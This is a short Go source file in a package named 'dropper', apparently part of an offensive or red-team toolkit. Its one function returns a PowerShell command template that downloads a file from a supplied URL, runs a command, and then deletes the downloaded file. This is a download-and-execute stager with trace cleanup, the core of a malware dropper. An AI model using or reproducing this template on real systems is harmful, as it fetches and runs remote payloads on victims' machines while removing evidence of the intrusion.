package dropper
func PowershellHTTP() string {
	return `powershell -c 'Invoke-WebRequest -Uri %s -OutFile %s; %s; Remove-Item %s'`
}
